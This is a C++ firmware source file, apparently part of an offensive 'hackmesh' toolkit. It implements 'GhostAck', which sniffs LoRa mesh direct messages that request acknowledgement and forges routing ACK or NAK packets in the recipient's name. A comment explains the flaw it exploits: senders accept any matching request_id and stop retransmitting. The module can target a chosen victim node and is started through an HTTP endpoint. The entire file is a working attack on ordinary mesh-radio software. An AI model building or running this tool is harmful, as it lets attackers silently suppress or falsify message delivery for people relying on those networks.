#include "ghostack.h"

#include <Arduino.h>
#include <string.h>

#include <pb_decode.h>

#include "api.h"
#include "control.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshpkt.h"

namespace hm {

static GhostAck *s_inst = nullptr;

void GhostAck::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;
  bus.subscribe([this](const Frame &f) { onFrame(f); });
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("ghostack: stopped by CONTROL/END");
    }
  });
  api.post("/api/tools/ghostack", [](Req &req, Res &res) {
    controlPostBody(CMD_GHOSTACK, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void GhostAck::applyCmd(const uint8_t *data, size_t len) {
  hackmesh_GhostAck cmd = hackmesh_GhostAck_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_GhostAck_fields, &cmd)) {
    logf("ghostack: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("ghostack: stop");
    return;
  }
  nak_ = (cmd.mode == 1);
  victim_ = cmd.victim;
  channel_ = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  keyLen_ = cmd.key.size > sizeof(key_) ? sizeof(key_) : cmd.key.size;
  memcpy(key_, cmd.key.bytes, keyLen_);
  active_ = true;
  logf("ghostack: start mode=%s victim=%s ch=0x%02x", nak_ ? "NAK" : "ACK",
       victim_ ? "filtered" : "all", channel_);
}

void GhostAck::forgeAck(uint32_t from, uint32_t to, uint32_t reqId) {
  // Data{portnum=ROUTING_APP(5), request_id=<their packet id>, payload=
  // Routing{error_reason}}. error NONE (empty payload) = false delivered ✓;
  // NO_RESPONSE(8) = false failure. The sender's ReliableRouter takes any
  // decoded packet with a matching request_id as an ack/nak and calls
  // stopRetransmission — the from is never checked against the real recipient.
  static const uint8_t nakPl[2] = {0x08, 0x08};  // Routing{error_reason=8 NO_RESPONSE}
  MeshSendOpts o;
  o.to = to;
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.portnum = 5;             // ROUTING_APP
  o.requestId = reqId;       // the whole forgery
  if (nak_) {
    o.payload = nakPl;
    o.payloadLen = sizeof(nakPl);
  }
  meshSendPacket(bus_, o);
}

void GhostAck::onFrame(const Frame &f) {
  if (!active_ || !bus_ || f.kind != Frame::RF || f.dir != Frame::RX || !f.payload || f.len < 16) return;
  MeshHeader h;
  memcpy(&h, f.payload, sizeof(h));
  if (h.to == 0xFFFFFFFFu) return;     // DMs only
  if (!(h.flags & 0x08)) return;       // want_ack flag (PACKET_FLAGS_WANT_ACK_MASK)
  if (victim_ && h.to != victim_) return;
  if (h.from == victim_ && victim_) return;  // don't ghost the victim's own replies
  for (int i = 0; i < SEEN; i++)
    if (seenFrom_[i] == h.from && seenId_[i] == h.id) return;  // answered already
  seenFrom_[seenNext_] = h.from;
  seenId_[seenNext_] = h.id;
  seenNext_ = (seenNext_ + 1) % SEEN;
  logf("ghostack: %s 0x%08x -> 0x%08x id=0x%08x", nak_ ? "NAK" : "ACK", h.to, h.from, h.id);
  forgeAck(h.to, h.from, h.id);  // "from the recipient", to the sender
}

bool ghostAckRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
